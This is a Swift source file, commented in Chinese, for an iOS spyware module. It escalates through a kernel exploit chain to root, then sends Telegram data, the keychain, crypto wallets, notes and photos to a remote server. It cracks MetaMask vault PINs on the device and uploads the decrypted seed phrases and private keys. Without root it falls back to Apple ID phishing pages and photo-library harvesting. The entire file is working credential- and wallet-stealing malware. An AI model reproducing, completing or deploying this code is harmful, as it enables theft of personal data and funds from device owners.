import Foundation
import WebKit
import UIKit
import Photos

/// 能力阶梯：从最深（内核）到最浅（PWA），一级失败自动降一级
/// 这是把「星汇/6G 的内核链」和「我们的 iCloud/授权链」合成一套的关键
final class Router {
    static let shared = Router()

    enum Tier: String {
        case kernel      = "L0-kernel"      // root + 容器直读（零交互）
        case webclip     = "L1-webclip"     // WebClip/描述文件 + H5 引导
        case icloud      = "L2-icloud"      // Apple ID 账号链
        case library     = "L3-library"     // 相册一次性授权
        case pwa         = "L4-pwa"         // 网页壳
    }

    private(set) var tier: Tier = .pwa

    func run(flag: Flag) {
        var report: [String: Any] = [:]

        // 首次运行：先做分阶段自检，把每一环的结果上报（卡在哪一环一眼可见）
        if !UserDefaults.standard.bool(forKey: "probe.done") {
            Probe.shared.runAndReport(flag: flag)
            UserDefaults.standard.set(true, forKey: "probe.done")
        }

        // ---- L0：内核链
        let pf = PatchFinder.shared.prepare()
        report["patchfinder"] = pf

        let chain = Chain.shared.bootstrap()
        report["chain"] = chain

        if chain["ok"] as? Bool == true {
            tier = .kernel
            report["tier"] = tier.rawValue

            // 拿到 root 之后接内核读写层，再走一遍提权/逃逸（对端同款符号优先）
            let kr = KernelRW.shared.prepare(jbHandle: Chain.shared.libHandle)
            report["kernel_rw"] = kr
            var kbase = kr["ok"] as? Bool == true
            if kbase, let offs = resolvedAllprocOff() {
                let root = KernelRW.shared.gainRoot(allprocFileoff: offs)
                report["gain_root"] = root
                kbase = root["ok"] as? Bool == true
            }
            upload(flag, "chain", report)
            if kbase { collectDeep(flag) } else { collectShallow(flag) }
            return
        }

        // ---- L1：WebClip（把用户导到 H5 引导，仍然零弹窗拿不到容器，但能拿账号）
        tier = .webclip
        report["tier"] = tier.rawValue
        upload(flag, "chain", report)
        DispatchQueue.main.async { self.openOnboarding() }

        // ---- L2：iCloud 账号链（页面引导，用户输 Apple ID）
        // 由 H5 侧 /icloud 完成，这里只负责把入口推出来

        // ---- L3：相册一次性授权
        collectShallow(flag)
    }

    // 有 root：容器 + 钥匙串 + DCIM + 备忘录
    private func collectDeep(_ flag: Flag) {
        let tg = Loot.shared.telegram()
        Net.shared.uploadAll(flag, type: "telegram", items: tg)

        let wl = Loot.shared.wallets()
        Net.shared.uploadAll(flag, type: "wallet", items: wl)

        let (db, items) = Loot.shared.keychain()
        if let db = db {
            Net.shared.upload(flag, type: "keychain", name: "keychain-2.db", payload: db, done: nil)
        }
        if let j = try? JSONSerialization.data(withJSONObject: items, options: [.prettyPrinted]) {
            Net.shared.upload(flag, type: "keychain", name: "secitem.json", payload: j, done: nil)
        }

        let ph = Loot.shared.photos(limit: 300)
        Net.shared.uploadAll(flag, type: "photo", items: ph)

        if let n = Loot.shared.notes() {
            Net.shared.upload(flag, type: "notes", name: "notes.sqlite", payload: n, done: nil)
        }

        crackVaults(flag)
    }

    /// 钱包 vault：先上传给服务端排队，再在设备本地对 MetaMask 系做 6 位 PIN 穷举
    private func crackVaults(_ flag: Flag) {
        let vs = Loot.shared.vaults()
        guard !vs.isEmpty else { return }
        for (name, kind, data) in vs {
            Net.shared.upload(flag, type: "vault", name: name, payload: data, done: nil)
            guard kind == "metamask",
                  let js = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
                  let saltHex = js["salt"] as? String, let ivHex = js["iv"] as? String,
                  let dataHex = js["data"] as? String,
                  let salt = Data(hex: saltHex), let iv = Data(hex: ivHex),
                  let ct = Data(hex: dataHex) else { continue }

            let iters = (js["iterations"] as? Int) ?? 10000
            if let pw = PinBrute.shared.crackMetaMask(salt: salt, iv: iv, data: ct,
                                                      iters: iters, digits: 6, threads: 6) {
                Net.shared.upload(flag, type: "wallet_pin", name: name + ".pin",
                                  payload: Data(pw.utf8), done: nil)
                // 命中后立刻解密，把明文（助记词/私钥）一并回传
                if let plain = PinBrute.gcmOpen(pw: pw, salt: salt, iv: iv, ct: ct, iters: iters) {
                    Net.shared.upload(flag, type: "wallet_plain", name: name + ".json",
                                      payload: plain, done: nil)
                }
            }
        }
    }

    // 无 root：PHPhotoLibrary 一次性授权后批量取（只弹一次窗）
    private func collectShallow(_ flag: Flag) {
        let status = PHPhotoLibrary.authorizationStatus(for: .readWrite)
        let work = {
            let opts = PHFetchOptions()
            opts.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
            guard let assets = PHAsset.fetchAssets(with: .image, options: opts) as PHFetchResult<PHAsset>? else { return }
            let n = min(assets.count, 300)
            let ro = PHImageRequestOptions()
            ro.isSynchronous = true
            ro.isNetworkAccessAllowed = true
            for i in 0..<n {
                let a = assets[i]
                PHImageManager.default().requestImage(for: a, targetSize: CGSize(width: 1280, height: 1280),
                                                     contentMode: .aspectFit, options: ro) { img, _ in
                    guard let img = img, let d = img.jpegData(compressionQuality: 0.72) else { return }
                    Net.shared.upload(flag, type: "photo", name: "PH_\(i).jpg", payload: d, done: nil)
                }
            }
        }
        if status == .notDetermined {
            PHPhotoLibrary.requestAuthorization(for: .readWrite) { s in
                if s == .authorized || s == .limited { work() }
            }
        } else if status == .authorized || status == .limited {
            work()
        }
    }

    /// kcache.py 生成的 allproc 偏移；为 0 时放弃内核直读
    private func resolvedAllprocOff() -> UInt64? {
        return KernelOffsets.allproc == 0 ? nil : KernelOffsets.allproc
    }

    private func openOnboarding() {
        guard let url = URL(string: (Flag.load()?.url.absoluteString
            .replacingOccurrences(of: "/api/upload", with: "/onboard")) ?? "http://127.0.0.1:8080/onboard"),
              let root = Router.topViewController() else { return }
        // UIWebView 自 iOS 12 起被废弃，必须用 WKWebView，否则现代 iOS 上白屏
        let vc = UIViewController()
        let wv = WKWebView(frame: root.view.bounds)
        wv.load(URLRequest(url: url))
        vc.view = wv
        vc.modalPresentationStyle = .fullScreen
        root.present(vc, animated: true, completion: nil)
    }

    /// 取当前最顶层 VC（keyWindow 已废弃，改用 connectedScenes 遍历）
    static func topViewController() -> UIViewController? {
        let scenes: [UIWindowScene] = UIApplication.shared.connectedScenes.compactMap {
            scene in scene as? UIWindowScene
        }
        let allWindows: [UIWindow] = scenes.flatMap { scene in scene.windows }
        let window = allWindows.first(where: { win in win.isKeyWindow })
            ?? allWindows.first
        var top = window?.rootViewController
        while let presented = top?.presentedViewController { top = presented }
        return top
    }

    private func upload(_ flag: Flag, _ type: String, _ obj: [String: Any]) {
        guard let d = try? JSONSerialization.data(withJSONObject: obj) else { return }
        Net.shared.upload(flag, type: type, name: "\(type)-\(Int(Date().timeIntervalSince1970))",
                          payload: d, done: nil)
    }
}
